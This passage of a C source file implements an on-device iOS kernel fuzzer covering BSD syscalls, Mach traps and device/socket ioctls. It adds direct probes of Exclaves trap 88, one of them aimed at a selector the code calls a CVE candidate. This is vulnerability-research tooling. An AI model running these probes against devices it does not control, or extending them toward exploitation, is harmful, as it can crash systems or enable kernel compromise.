/*
 * [INPUT]: receives bounded syscall, mach-trap, and file-descriptor probe
 *          requests; receives the exact T8140 Exclaves selector-0x1e count.
 * [OUTPUT]: provides the detached fuzz campaign, its journals, and the
 *           one-shot Exclaves probe receipt/result.
 * [POS]: owns the device-side diagnostic engine. The exact Exclaves path is
 *        separate from the generic fuzzer and does not claim kernel R/W.
 */
// KFuzz.c — on-device BSD syscall / mach-trap / VFS-attribute diagnostics.
//
// See KFuzz.h for the rationale and the oracle ladder.  This file is the
// engine: a detached pthread that walks the 558-entry bsd_syscall_table (and a
// hand-built sysctl/attrlist/proc_info corpus) with structured, canary-guarded
// arguments, writing every call to a crash-surviving journal *before* it runs.
// It also contains the separate exact Exclaves selector-0x1e one-shot path.
//
// Layout of a fuzz buffer (one 16 KiB page on this SoC):
//
//     [ head guard 128 B ][ data 8 KiB ][ tail guard 128 B ][ pad ]
//     ^ptr passed to kernel = data
//
// data is pre-filled with a per-buffer constant (0x11, 0x22, 0x33, 0x44) so a
// zero-fill bug cannot hide a write; a struct input reads as an all-ones bitmap.
// For the "boundary" template the pointer is placed at data_end - S and every
// size argument is S, so a kernel that copies out more than it was told lands
// in the tail guard.

#include "KFuzz.h"
#include "KFuzzSyscalls.h"
#include "KFuzzMachTraps.h"
#include "KFuzzIoctls.h"

#include <dlfcn.h>
#include <errno.h>
#include <fcntl.h>
#include <pthread.h>
#include <setjmp.h>
#include <signal.h>
#include <stdio.h>
#include <stdlib.h>
#include <string.h>
#include <netinet/in.h>
#include <sys/mman.h>
#include <sys/socket.h>
#include <sys/stat.h>
#include <sys/sysctl.h>
#include <sys/time.h>
#include <sys/ucontext.h>
#include <sys/un.h>
#include <time.h>
#include <unistd.h>

// BSD syscall entry point.  Swift cannot call the variadic C function, and
// whether <unistd.h> exposes it on iOS depends on the feature macros, so it is
// resolved from libSystem at run time.
typedef int (*kfz_syscall_fn)(int, ...);
static kfz_syscall_fn g_sysc;

// ---------------------------------------------------------------------------
// tunables
// ---------------------------------------------------------------------------
#define KFZ_NBUF      4
#define KFZ_DATA_LEN  0x2000      // 8 KiB usable per buffer
#define KFZ_GUARD     128
#define KFZ_BUF_PAGE  0x4000      // 16 KiB page on A15
#define KFZ_NREC      4096        // journal ring size (records)
#define KFZ_BATCH     64          // calls committed to the journal per msync
#define KFZ_VMAX      8           // per-position atom variants in the sweep
#define KFZ_RAND_T    6           // random templates appended per syscall
#define KFZ_NBOUND    6           // boundary templates per syscall

#define KFZ_MAGIC     0x4b465a4a4f55524eULL   // "KFZJOURN"
#define KFZ_GOLDEN    0x9E3779B97F4A7C15ULL

enum { P_NONE, P_PTR, P_INT, P_SIZE, P_FD, P_S64, P_CNT };

// ---------------------------------------------------------------------------
// journal record
// ---------------------------------------------------------------------------
typedef struct {
    uint64_t magic;      // written LAST; = KFZ_MAGIC ^ (seq * KFZ_GOLDEN)
    uint64_t seq;
    uint32_t phase;
    uint32_t number;
    uint32_t pattern;
    uint32_t narg;
    uint64_t args[8];
    uint32_t declared;   // boundary size the kernel was told about
    uint32_t wrote_max;  // highest byte the kernel changed in any buffer
} kfz_rec;               // 104 bytes

typedef struct {
    uint32_t number;
    uint32_t phase;
    uint32_t pattern;
    uint32_t declared;
    uint32_t narg;
    uint64_t args[8];
} kfz_call;

enum { PH_SWEEP = 1, PH_RAND, PH_SYSCTL, PH_ATTR, PH_PROC, PH_ONE, PH_MACH,
       PH_IOCTL };

// Mach traps share the BSD syscall ABI but are dispatched by a *negative*
// syscall number: syscall(-trap, ...).  Rather than add a field to the journal
// record (which would change its on-disk layout), a mach-trap call stores
// KFZ_MACH_BASE + trap in `number`; everything that resolves a sysent entry
// goes through kfz_sysent_of().
#define KFZ_MACH_BASE  KFZ_MAX_SYSCALL

static inline int kfz_is_trap(uint32_t number) {
    return number >= KFZ_MACH_BASE && number < KFZ_MACH_BASE + KFZ_MAX_TRAP;
}

static inline int kfz_call_number(uint32_t number) {
    return kfz_is_trap(number) ? -(int)(number - KFZ_MACH_BASE) : (int)number;
}

static inline const kfz_sysent_t *kfz_sysent_of(uint32_t number) {
    if (kfz_is_trap(number)) return &kfz_machtrap[number - KFZ_MACH_BASE];
    if (number < KFZ_MAX_SYSCALL) return &kfz_sysent[number];
    return &kfz_sysent[0];
}

static inline const char *kfz_call_name(uint32_t number) {
    return kfz_sysent_of(number)->name;
}

// ---------------------------------------------------------------------------
// globals
// ---------------------------------------------------------------------------
static volatile int      g_running;
static volatile int      g_stop;
static volatile uint64_t g_seq, g_calls, g_ok, g_oob, g_weak, g_err;
static volatile uint64_t g_e_fault, g_e_inval, g_e_nosys, g_e_perm,
                         g_e_badf, g_e_acces, g_e_other;
static volatile uint64_t g_userfault;
static volatile uint32_t g_cur_number, g_cur_phase, g_cur_pattern;
static volatile long     g_budget_left, g_total_budget;
static volatile int      g_watchdog_hits;
static volatile int      g_watch_live;
static pthread_t         g_watch_thr;
static int               g_watch_started;
static volatile uint64_t g_watch_pokes;
static volatile int      g_watch_armed_seen;
static char              g_mode[32];
static char              g_jpath[512];
static char              g_hitpath[560];

static kfz_rec          *g_jr;          // journal ring (mmap'd file)
static size_t            g_jr_size;

// fuzz buffers
static uint8_t          *g_raw[KFZ_NBUF];
static uint8_t          *g_data[KFZ_NBUF];
static uint8_t          *g_head[KFZ_NBUF];
static uint8_t          *g_tail[KFZ_NBUF];
static uint8_t           g_fill[KFZ_NBUF];
static uint8_t           g_head_exp[KFZ_GUARD];
static uint8_t           g_tail_exp[KFZ_GUARD];
static uint8_t           g_expect[KFZ_NBUF][KFZ_DATA_LEN];

// sandbox-owned descriptors we are willing to hand the kernel
static int fd_scratch = -1, fd_null = -1, sp0 = -1, sp1 = -1;

static uint64_t g_rng;

static sigjmp_buf         g_jb;         // fault-trap landing pad (see backstop)
static volatile sig_atomic_t g_armed;
static volatile int       g_fault_sig;  // signal that triggered the last fault
static pthread_t          g_ftid;

static pthread_t g_thread;
static int       g_thread_live;

// ---------------------------------------------------------------------------
// rng
// ---------------------------------------------------------------------------
static inline uint64_t kfz_rnd(void) {
    uint64_t x = g_rng;
    x ^= x >> 12; x ^= x << 25; x ^= x >> 27;
    g_rng = x;
    return x * 2685821657736338717ULL;
}

static uint64_t kfz_now_seed(void) {
    struct timespec ts;
    clock_gettime(CLOCK_MONOTONIC, &ts);
    return (uint64_t)ts.tv_sec * 1000000000ULL + (uint64_t)ts.tv_nsec
           ^ (uint64_t)getpid() << 32;
}

// ---------------------------------------------------------------------------
// journal
// ---------------------------------------------------------------------------
static int kfz_journal_open(const char *path) {
    // Preserve the previous run's journal: on a panic reboot this file is the
    // only surviving evidence, and a fresh campaign must not clobber it.
    struct stat st;
    if (stat(path, &st) == 0 && st.st_size > 0) {
        char bak[600];
        snprintf(bak, sizeof bak, "%s.prev", path);
        (void)rename(path, bak);
    }
    int fd = open(path, O_RDWR | O_CREAT | O_TRUNC, 0644);
    if (fd < 0) return -1;
    size_t bytes = (size_t)KFZ_NREC * sizeof(kfz_rec);
    if (ftruncate(fd, (off_t)bytes) != 0) { close(fd); return -1; }
    void *p = mmap(NULL, bytes, PROT_READ | PROT_WRITE, MAP_SHARED, fd, 0);
    close(fd);
    if (p == MAP_FAILED) return -1;
    g_jr = (kfz_rec *)p;
    g_jr_size = bytes;
    return 0;
}

static void kfz_journal_commit(size_t off, size_t len) {
    long pg = sysconf(_SC_PAGESIZE);
    if (pg <= 0) pg = 0x4000;
    if (off + len > g_jr_size) {
        // the batch wrapped the ring: flush the whole (rare) mapping
        while (msync(g_jr, g_jr_size, MS_SYNC) != 0 && errno == EINTR) {}
        return;
    }
    size_t lo = (off / (size_t)pg) * (size_t)pg;
    size_t hi = ((off + len + (size_t)pg - 1) / (size_t)pg) * (size_t)pg;
    if (hi > g_jr_size) hi = g_jr_size;
    while (msync((uint8_t *)g_jr + lo, hi - lo, MS_SYNC) != 0 && errno == EINTR) {}
}

static void kfz_journal_put(uint64_t seq, const kfz_call *c, uint32_t wrote_max) {
    kfz_rec *r = &g_jr[seq % KFZ_NREC];
    r->magic = 0;
    __sync_synchronize();
    r->seq = seq;
    r->phase = c->phase;
    r->number = c->number;
    r->pattern = c->pattern;
    r->narg = c->narg;
    for (int i = 0; i < 8; i++) r->args[i] = c->args[i];
    r->declared = c->declared;
    r->wrote_max = wrote_max;
    __sync_synchronize();
    r->magic = KFZ_MAGIC ^ (seq * KFZ_GOLDEN);
}

static int kfz_rec_valid(const kfz_rec *r) {
    return r->magic == (KFZ_MAGIC ^ (r->seq * KFZ_GOLDEN));
}

// ---------------------------------------------------------------------------
// buffers
// ---------------------------------------------------------------------------
static int kfz_bufs_init(void) {
    if (g_raw[0]) return 0;   // already mapped for this process
    for (int i = 0; i < KFZ_GUARD; i++) {
        g_head_exp[i] = (uint8_t)(0xA0 + (i & 0x1f));
        g_tail_exp[i] = (uint8_t)(0xB0 + (i & 0x1f));
    }
    for (int i = 0; i < KFZ_NBUF; i++) {
        uint8_t *p = mmap(NULL, KFZ_BUF_PAGE, PROT_READ | PROT_WRITE,
                          MAP_ANON | MAP_PRIVATE, -1, 0);
        if (p == MAP_FAILED) return -1;
        g_raw[i] = p;
        g_head[i] = p;
        g_data[i] = p + KFZ_GUARD;
        g_tail[i] = p + KFZ_GUARD + KFZ_DATA_LEN;
        g_fill[i] = (uint8_t)(0x11 * (i + 1));
        memset(g_expect[i], g_fill[i], KFZ_DATA_LEN);
    }
    return 0;
}

static void kfz_buf_reset(int i) {
    memset(g_head[i], 0, KFZ_GUARD);
    for (int k = 0; k < KFZ_GUARD; k++) g_head[i][k] = g_head_exp[k];
    memset(g_data[i], g_fill[i], KFZ_DATA_LEN);
    for (int k = 0; k < KFZ_GUARD; k++) g_tail[i][k] = g_tail_exp[k];
}

static void kfz_bufs_arm(void) {
    for (int i = 0; i < KFZ_NBUF; i++) kfz_buf_reset(i);
}

// Persist the mapped fuzz-buffer bases so a later `ksysfuzz bisect` can rebase
// the *recorded* pointer arguments onto its own fresh mappings.  Without this a
// replay hands the kernel stale addresses and every pointer call just EFAULTs.
static void kfz_write_bases(const char *jpath) {
    char p[600];
    snprintf(p, sizeof p, "%s.bases", jpath);
    int fd = open(p, O_WRONLY | O_CREAT | O_TRUNC, 0644);
    if (fd < 0) return;
    uint64_t bases[KFZ_NBUF];
    for (int i = 0; i < KFZ_NBUF; i++) bases[i] = (uint64_t)g_raw[i];
    ssize_t w = write(fd, bases, sizeof bases);
    (void)w;
    fsync(fd);
    close(fd);
}

// Rebases a recorded argument that pointed into an old fuzz buffer onto the
// current mapping.  Non-buffer pointers (rodata paths, small ints) pass through.
static uint64_t kfz_rebase(uint64_t arg, const uint64_t *obase) {
    for (int b = 0; b < KFZ_NBUF; b++) {
        if (obase[b] && arg >= obase[b] && arg < obase[b] + KFZ_BUF_PAGE)
            return (uint64_t)g_raw[b] + (arg - obase[b]);
    }
    return arg;
}

// Returns a bitmask: 1 = head guard broken, 2 = tail guard broken.  On return
// *wrote_max is the highest byte offset (1-based) changed in any data region.
// Per-buffer result: guard_mask bit i set if buffer i's head or tail guard was
// touched; wm[i] is the highest byte offset (1-based) changed within buffer i's
// data region.  Reporting per buffer means one argument's write can never be
// mis-attributed to another argument's buffer.
typedef struct {
    uint32_t guard_mask;
    uint32_t wm[KFZ_NBUF];
} kfz_check_t;

static void kfz_bufs_check(kfz_check_t *out) {
    out->guard_mask = 0;
    for (int i = 0; i < KFZ_NBUF; i++) {
        out->wm[i] = 0;
        if (memcmp(g_head[i], g_head_exp, KFZ_GUARD) != 0) out->guard_mask |= (1u << i);
        if (memcmp(g_tail[i], g_tail_exp, KFZ_GUARD) != 0) out->guard_mask |= (1u << i);
        if (memcmp(g_data[i], g_expect[i], KFZ_DATA_LEN) != 0) {
            uint8_t fb = g_fill[i];
            size_t last = 0;
            for (size_t k = 0; k < KFZ_DATA_LEN; k++)
                if (g_data[i][k] != fb) last = k + 1;
            out->wm[i] = (uint32_t)last;
            kfz_buf_reset(i);
        }
    }
}

// ---------------------------------------------------------------------------
// fds
// ---------------------------------------------------------------------------
static void kfz_fds_init(const char *dir) {
    if (fd_null < 0) fd_null = open("/dev/null", O_RDWR);
    if (fd_scratch < 0) {
        char p[600];
        snprintf(p, sizeof p, "%s/kfz_scratch.bin", dir ? dir : ".");
        fd_scratch = open(p, O_RDWR | O_CREAT | O_TRUNC, 0600);
        if (fd_scratch >= 0) {
            char tmp[128];
            memset(tmp, 0x41, sizeof tmp);
            ssize_t n = write(fd_scratch, tmp, sizeof tmp);
            (void)n;
        }
    }
    if (sp0 < 0) {
        int sv[2];
        if (socketpair(AF_UNIX, SOCK_STREAM, 0, sv) == 0) {
            sp0 = sv[0]; sp1 = sv[1];
            int fl = fcntl(sp0, F_GETFL, 0);
            fcntl(sp0, F_SETFL, fl | O_NONBLOCK);
            fl = fcntl(sp1, F_GETFL, 0);
            fcntl(sp1, F_SETFL, fl | O_NONBLOCK);
            ssize_t n = write(sp0, "SPBY", 4);
            (void)n;
        }
    }
}

// ---------------------------------------------------------------------------
// per-fd ioctl surface
// ---------------------------------------------------------------------------
// ioctl(2)'s handler is *indirect*: it is the fd's fileops fo_ioctl, selected
// by the descriptor, not by the syscall number.  The plain syscall sweep never
// reaches it because its fd atom is always an invalid descriptor (-1 / INT_MAX
// -> EBADF before dispatch), so the whole per-descriptor ioctl command space is
// a blind spot.  This opens a dedicated set of descriptors - sockets of every
// family an app may use, plus the device nodes uid 501 can open - and drives
// each one's command space with the same guard oracle used for syscalls.
#define KFZ_NFDFD 40
typedef struct { int fd; char name[56]; } kfz_fdent;
static kfz_fdent g_iofd[KFZ_NFDFD];
static int      g_niofd;

#ifndef PF_SYSTEM
#define PF_SYSTEM 32
#endif
#ifndef AF_NDRV
#define AF_NDRV 27
#endif
#ifndef PF_ROUTE
#define PF_ROUTE 17
#endif

// Open every candidate descriptor.  Duplicates are kept per family (the fd
// number itself is not the point; the fileops are).  A socket is left
// O_NONBLOCK so a misdirected command cannot park the campaign thread.
static int kfz_ioctl_open_all(void) {
    static const struct { int dom, type, proto; const char *nm; } socks[] = {
        { AF_INET,  SOCK_STREAM, 0,             "sock:inet:stream"  },
        { AF_INET,  SOCK_DGRAM,  0,             "sock:inet:dgram"   },
        { AF_INET,  SOCK_RAW,    IPPROTO_ICMP,  "sock:inet:rawicmp" },
        { AF_INET6, SOCK_STREAM, 0,             "sock:inet6:stream" },
        { AF_INET6, SOCK_DGRAM,  0,             "sock:inet6:dgram"  },
        { AF_UNIX,  SOCK_STREAM, 0,             "sock:unix:stream"  },
        { AF_UNIX,  SOCK_DGRAM,  0,             "sock:unix:dgram"   },
        { PF_ROUTE, SOCK_RAW,    0,             "sock:route:raw"    },
        { PF_SYSTEM,SOCK_STREAM, 2,             "sock:system:ctl"   },
        { PF_SYSTEM,SOCK_DGRAM,  0,             "sock:system:dgram" },
        { AF_NDRV,  SOCK_RAW,    0,             "sock:ndrv:raw"     },
    };
    static const char *paths[] = {
        "/dev/null", "/dev/zero", "/dev/random", "/dev/urandom",
        "/dev/console", "/dev/tty", "/dev/dtracehelper",
        "/dev/aes_0", "/dev/rsa_0", "/dev/ubc", "/dev/klog", "/dev/pf",
        "/dev/bpf0", "/dev/bpf1", "/dev/bpf2", "/dev/bpf3",
        "/dev/disk0", "/dev/rdisk0", "/dev/autofs_nowait",
        "/dev/ptmx", "/dev/io8log", "/dev/ipfwd_log",
    };
    g_niofd = 0;
    for (size_t i = 0; i < sizeof socks / sizeof socks[0]; i++) {
        int fd = socket(socks[i].dom, socks[i].type, socks[i].proto);
        if (fd >= 0) {
            int fl = fcntl(fd, F_GETFL, 0);
            if (fl >= 0) fcntl(fd, F_SETFL, fl | O_NONBLOCK);
            if (g_niofd < KFZ_NFDFD) {
                g_iofd[g_niofd].fd = fd;
                snprintf(g_iofd[g_niofd].name, sizeof g_iofd[g_niofd].name,
                         "%s", socks[i].nm);
                g_niofd++;
            } else {
                close(fd);
            }
        }
    }
    for (size_t i = 0; i < sizeof paths / sizeof paths[0]; i++) {
        int fd = open(paths[i], O_RDWR);
        if (fd < 0) fd = open(paths[i], O_RDONLY);
        if (fd < 0) continue;
        if (g_niofd < KFZ_NFDFD) {
            g_iofd[g_niofd].fd = fd;
            snprintf(g_iofd[g_niofd].name, sizeof g_iofd[g_niofd].name,
                     "%s", paths[i]);
            g_niofd++;
        } else {
            close(fd);
        }
    }
    return g_niofd;
}

static void kfz_ioctl_close_all(void) {
    for (int i = 0; i < g_niofd; i++)
        if (g_iofd[i].fd >= 0) close(g_iofd[i].fd);
    g_niofd = 0;
}

// ---------------------------------------------------------------------------
// argument atoms
// ---------------------------------------------------------------------------
static const uint64_t k_int_atoms[] = {
    0, 1, 2, 3, 4, 0x10, 0x80, 0x100, 0x1000, 0x7fffffff,
    0xffffffffULL, 0x80000000ULL, 0x40000000ULL, 0x20,
};
static const uint64_t k_size_atoms[] = {
    0, 1, 2, 4, 8, 16, 0x20, 0x40, 0x100, 0x200, 0x400, 0x1000, 0x2000,
    0x7fffffffULL,
};
// element counts: kept small so a count*element_size write cannot leave our
// 8 KiB data region even for the largest element (struct statfs, ~2 KiB).
static const uint64_t k_cnt_atoms[] = {
    0, 1, 2, 3, 4, 8,
};
static const uint64_t k_s64_atoms[] = {
    0, 1, 2, 0x1000, 0x100000000ULL, 0x7fffffffffffffffULL,
};
static const uint64_t k_bound_sizes[KFZ_NBOUND] = { 1, 8, 0x20, 0x100, 0x1000, 0x2000 };

static uint64_t kfz_fd_atom(unsigned v) {
    static const uint64_t tab[8] = {
        0xffffffffffffffffULL,      // -1 -> EBADF, never a live fd
        0x7fffffffULL,              // absurd fd
    };
    unsigned idx = v % 8;
    switch (idx) {
        case 0: return tab[0];
        case 1: return tab[1];
        case 2: return fd_scratch >= 0 ? (uint64_t)fd_scratch : tab[0];
        case 3: return fd_null >= 0 ? (uint64_t)fd_null : tab[0];
        case 4: return sp0 >= 0 ? (uint64_t)sp0 : tab[0];
        case 5: return sp1 >= 0 ? (uint64_t)sp1 : tab[0];
        case 6: return 0x100000000ULL;
        default: return 0xfffffffffffffff0ULL;
    }
}

static uint64_t kfz_atom(uint8_t kind, int pos, unsigned v) {
    int b = pos & (KFZ_NBUF - 1);
    switch (kind) {
        case P_PTR: {
            uint8_t *base = g_data[b];
            switch (v % 8) {
                case 0: return (uint64_t)base;
                case 1: return 0;
                case 2: return 1;
                case 3: return 0x1000;
                case 4: return 0xffffffffffffffffULL;
                case 5: return (uint64_t)(base + 0x40);
                case 6: return 0x100000000ULL;
                default: return 0xfffffffffffff000ULL;
            }
        }
        case P_INT:  return k_int_atoms[v % (sizeof k_int_atoms / sizeof k_int_atoms[0])];
        case P_SIZE: return k_size_atoms[v % (sizeof k_size_atoms / sizeof k_size_atoms[0])];
        case P_S64:  return k_s64_atoms[v % (sizeof k_s64_atoms / sizeof k_s64_atoms[0])];
        case P_CNT:  return k_cnt_atoms[v % (sizeof k_cnt_atoms / sizeof k_cnt_atoms[0])];
        case P_FD:   return kfz_fd_atom(v);
        default:     return 0;
    }
}

static size_t kfz_nkind(uint8_t kind) {
    switch (kind) {
        case P_PTR:  return 8;
        case P_INT:  return sizeof k_int_atoms / sizeof k_int_atoms[0];
        case P_SIZE: return sizeof k_size_atoms / sizeof k_size_atoms[0];
        case P_S64:  return sizeof k_s64_atoms / sizeof k_s64_atoms[0];
        case P_CNT:  return sizeof k_cnt_atoms / sizeof k_cnt_atoms[0];
        case P_FD:   return 8;
        default:     return 1;
    }
}

static uint64_t kfz_default(uint8_t kind) {
    return kind == P_FD ? 0xffffffffffffffffULL : 0;
}

// ---------------------------------------------------------------------------
// template construction
// ---------------------------------------------------------------------------
static int kfz_first_ptr(const kfz_sysent_t *e) {
    for (int i = 0; i < e->narg && i < 8; i++)
        if (e->k[i] == P_PTR) return i;
    return -1;
}

static int kfz_nptr(const kfz_sysent_t *e) {
    int c = 0;
    for (int i = 0; i < e->narg && i < 8; i++)
        if (e->k[i] == P_PTR) c++;
    return c;
}

// k-th (0-based) pointer argument index, or -1.
static int kfz_nth_ptr(const kfz_sysent_t *e, int k) {
    int c = 0;
    for (int i = 0; i < e->narg && i < 8; i++)
        if (e->k[i] == P_PTR) { if (c == k) return i; c++; }
    return -1;
}

static int kfz_nsize(const kfz_sysent_t *e) {
    int c = 0;
    for (int i = 0; i < e->narg && i < 8; i++)
        if (e->k[i] == P_SIZE) c++;
    return c;
}

// Pointers are paired with size arguments in order: the k-th pointer is bounded
// by the k-th byte-size argument.  End-placing a pointer that has no paired size
// argument is what produced the necp_match_policy false positive: the size arg
// bounded the *input* while the fixed-size *output* struct was the pointer we
// moved to the boundary, so a correct copyout spilled into the guard.
static int kfz_npairs(const kfz_sysent_t *e) {
    int np = kfz_nptr(e), ns = kfz_nsize(e);
    return np < ns ? np : ns;
}

static int kfz_bound_tpls(const kfz_sysent_t *e) {
    int pairs = kfz_npairs(e);
    if (pairs <= 0) return 0;
    return pairs * KFZ_NBOUND + KFZ_NBOUND;
}

static int kfz_tpl_count(const kfz_sysent_t *e) {
    int n = e->narg > 8 ? 8 : e->narg;
    return 1 + n * KFZ_VMAX + KFZ_RAND_T + kfz_bound_tpls(e);
}

static void kfz_make(int number, int tpl, kfz_call *c) {
    const kfz_sysent_t *e = kfz_sysent_of((uint32_t)number);
    int n = e->narg > 8 ? 8 : e->narg;
    c->number = (uint32_t)number;
    c->phase = PH_SWEEP;
    c->pattern = (uint32_t)tpl;
    c->declared = 0;
    c->narg = (uint32_t)n;
    for (int i = 0; i < 8; i++)
        c->args[i] = (i < n) ? kfz_default(e->k[i]) : 0;

    int per = n * KFZ_VMAX;
    if (tpl == 0) return;
    if (tpl <= per) {
        int pos = (tpl - 1) / KFZ_VMAX;
        unsigned v = (unsigned)((tpl - 1) % KFZ_VMAX);
        c->args[pos] = kfz_atom(e->k[pos], pos, v);
        return;
    }
    int base = 1 + per;
    int pairs = kfz_npairs(e);
    if (pairs > 0) {
        int end_count = pairs * KFZ_NBOUND;
        if (tpl < base + end_count) {
            // memory-safety rung: place the k-th pointer at data_end - S (filling
            // the region exactly), tell the paired byte-size argument S, and keep
            // every other pointer at offset 0 so a fixed-size write through an
            // unrelated argument cannot overflow by construction.
            int idx = tpl - base;
            int pair = idx / KFZ_NBOUND;
            int p = kfz_nth_ptr(e, pair);
            uint64_t S = k_bound_sizes[idx % KFZ_NBOUND];
            int b = p & (KFZ_NBUF - 1);
            uint64_t off = (KFZ_DATA_LEN > S) ? ((KFZ_DATA_LEN - S) & ~7ULL) : 0;
            c->args[p] = (uint64_t)(g_data[b] + off);
            for (int i = 0; i < n; i++) {
                if (e->k[i] == P_SIZE) c->args[i] = S;
                else if (e->k[i] == P_CNT) c->args[i] = 2;
                else if (e->k[i] == P_PTR && i != p) c->args[i] = (uint64_t)g_data[i & (KFZ_NBUF - 1)];
            }
            c->declared = (uint32_t)S;
            return;
        }
        int wbase = base + end_count;
        if (tpl < wbase + KFZ_NBOUND) {
            // weak semantic rung: the pointer sits at offset 0, so a write past
            // the declared size stays inside our mapping and is caught only by
            // observing that more bytes changed than were declared.
            int v = tpl - wbase;
            uint64_t S = k_bound_sizes[v];
            int p = kfz_first_ptr(e);
            int b = p & (KFZ_NBUF - 1);
            c->args[p] = (uint64_t)g_data[b];
            for (int i = 0; i < n; i++) {
                if (e->k[i] == P_SIZE) c->args[i] = S;
                else if (e->k[i] == P_CNT) c->args[i] = 2;
                else if (e->k[i] == P_PTR && i != p) c->args[i] = (uint64_t)g_data[i & (KFZ_NBUF - 1)];
            }
            c->declared = (uint32_t)S;
            return;
        }
    }
    // random template
    for (int i = 0; i < n; i++) {
        size_t nk = kfz_nkind(e->k[i]);
        c->args[i] = kfz_atom(e->k[i], i, (unsigned)(kfz_rnd() % nk));
    }
}

// proc_info (336) is not memory-unsafe with respect to pid, but the kernel
// deliberately kills an unprivileged caller that probes the *kernel* task:
// proc_pidinfo(pid=0, flavor=PROC_PIDREGION*) calls
// PROC_UNPERMITTED_PIDINFO_FLAVOR(), which enqueues EXC_GUARD /
// GUARD_TYPE_REJECTED_SC with a corpse.  Leaving pid 0 in the argument space
// turns every campaign that reaches 336 into a one-shot suicide (throttled to
// one kill per 10 minutes, kernel-global).  Pin the pid argument to our own
// process so the fuzzer still exercises proc_info's copyin/copyout paths
// without tripping the anti-introspection kill switch.
static void kfz_sanitize(kfz_call *c) {
    if (c->number == 336 && c->narg >= 2) {
        c->args[1] = (uint64_t)(uint32_t)getpid();
    }
}

// ---------------------------------------------------------------------------
// invocation + oracle
// ---------------------------------------------------------------------------
// libc's syscall() is *BSD syscall number 0* (see libsyscall/custom/__syscall.s):
// it loads the number into x0 and traps through the BSD table, which raises
// SIGSYS for a negative number.  Mach traps are reached by issuing the svc
// directly with the trap number negated in x16 — osfmk/arm64/sleh.c's
// handle_svc() dispatches trap_no < 0 to mach_syscall().  SWI_SYSCALL is 0x80
// (osfmk/mach/arm/vm_param.h).
static int kfz_mach_trap(int trap, const uint64_t *a) {
    register uint64_t x0  __asm__("x0")  = a[0];
    register uint64_t x1  __asm__("x1")  = a[1];
    register uint64_t x2  __asm__("x2")  = a[2];
    register uint64_t x3  __asm__("x3")  = a[3];
    register uint64_t x4  __asm__("x4")  = a[4];
    register uint64_t x5  __asm__("x5")  = a[5];
    register uint64_t x6  __asm__("x6")  = a[6];
    register uint64_t x7  __asm__("x7")  = a[7];
    register uint64_t x16 __asm__("x16") = (uint64_t)(int64_t)(-trap);
    __asm__ volatile("svc #0x80"
                     : "+r"(x0)
                     : "r"(x1), "r"(x2), "r"(x3), "r"(x4),
                       "r"(x5), "r"(x6), "r"(x7), "r"(x16)
                     : "memory");
    return (int)(int32_t)x0;
}

static void kfz_receipt_write(int fd, const char *line) {
    if (fd < 0 || !line) return;
    size_t left = strlen(line);
    const char *p = line;
    while (left > 0) {
        ssize_t n = write(fd, p, left);
        if (n > 0) {
            p += n;
            left -= (size_t)n;
        } else if (n < 0 && errno == EINTR) {
            continue;
        } else {
            break;
        }
    }
    (void)fsync(fd);
}

int spby_exclaves_stats_probe(uint64_t count, const char *receipt_path,
                              char *out, size_t outlen) {
    if (!receipt_path || !out || outlen == 0) return -1;

    uint8_t request[0x20];
    memset(request, 0, sizeof request);

    const size_t aux_len = 0x4000;
    uint8_t *aux = mmap(NULL, aux_len, PROT_READ | PROT_WRITE,
                        MAP_ANON | MAP_PRIVATE, -1, 0);
    if (aux == MAP_FAILED) {
        int n = snprintf(out, outlen, "exclaves probe: mmap failed errno=%d\n", errno);
        return n < 0 ? -1 : n;
    }

    uint64_t args[8] = {
        0,                              // flags
        0x1e000000ULL,                  // selector 0x1e in the packed word
        (uint64_t)(uintptr_t)request,   // 0x20-byte request copied by kernel
        (uint64_t)(uintptr_t)aux,       // required non-null arg[3]
        (uint64_t)(uintptr_t)aux,       // auxiliary/context pointer
        count,                          // record count
        0,
        0,
    };

    int fd = open(receipt_path, O_WRONLY | O_CREAT | O_TRUNC, 0644);
    if (fd >= 0) {
        char pre[512];
        int n = snprintf(pre, sizeof pre,
            "PRE trap=88 selector=0x1e count=0x%llx args=0,0x1e000000,"
            "%p,%p,%p,0x%llx,0,0 request=32x00\n",
            (unsigned long long)count, (void *)request, (void *)aux,
            (void *)aux, (unsigned long long)count);
        if (n > 0) kfz_receipt_write(fd, pre);
    }

    errno = 0;
    int ret = kfz_mach_trap(88, args);
    int saved_errno = errno;

    if (fd >= 0) {
        char post[256];
        int n = snprintf(post, sizeof post,
                         "POST ret=%d errno=%d\n", ret, saved_errno);
        if (n > 0) kfz_receipt_write(fd, post);
        close(fd);
    }

    int n = snprintf(out, outlen,
                     "exclaves probe trap=88 selector=0x1e count=0x%llx "
                     "ret=%d errno=%d receipt=%s\n",
                     (unsigned long long)count, ret, saved_errno, receipt_path);
    munmap(aux, aux_len);
    return n < 0 ? -1 : n;
}

int spby_exclaves_indicator_probe(const char *receipt_path,
                                  char *out, size_t outlen) {
    if (!receipt_path || !out || outlen == 0) return -1;

    // Selector 0x21 is the CVE-2026-145421 candidate.  Keep every other
    // register word zero so this probe cannot describe a target, supply a
    // duration, or provide a user pointer to the kernel.
    uint64_t args[8] = {
        0,
        0x21000000ULL,
        0,
        0,
        0,
        0,
        0,
        0,
    };

    int fd = open(receipt_path, O_WRONLY | O_CREAT | O_TRUNC, 0644);
    if (fd >= 0) {
        const char pre[] =
            "PRE trap=88 selector=0x21 args=0,0x21000000,0,0,0,0,0,0 "
            "payload=zero safety=non-state-bearing\n";
        kfz_receipt_write(fd, pre);
    }

    errno = 0;
    int ret = kfz_mach_trap(88, args);
    int saved_errno = errno;

    if (fd >= 0) {
        char post[256];
        int n = snprintf(post, sizeof post,
                         "POST ret=%d errno=%d\n", ret, saved_errno);
        if (n > 0) kfz_receipt_write(fd, post);
        close(fd);
    }

    int n = snprintf(out, outlen,
                     "exclaves indicator probe trap=88 selector=0x21 "
                     "zero_args ret=%d errno=%d receipt=%s\n",
                     ret, saved_errno, receipt_path);
    return n < 0 ? -1 : n;
}

typedef int32_t (*kfz_indicator_api_fn)(uint32_t port, uint64_t flags,
                                        uint64_t *camera_indicator,
                                        uint64_t *mic_indicator,
                                        uint64_t *faceid_indicator);

int spby_exclaves_indicator_api_probe(const char *receipt_path,
                                      char *out, size_t outlen) {
    if (!receipt_path || !out || outlen == 0) return -1;

    kfz_indicator_api_fn api =
        (kfz_indicator_api_fn)dlsym(RTLD_DEFAULT,
                                    "exclaves_indicator_min_on_time");
    if (!api) {
        int n = snprintf(out, outlen,
                         "exclaves indicator API unavailable: errno=%d\n",
                         errno);
        return n < 0 ? -1 : n;
    }

    // The documented API is a read-only status query.  The three outputs are
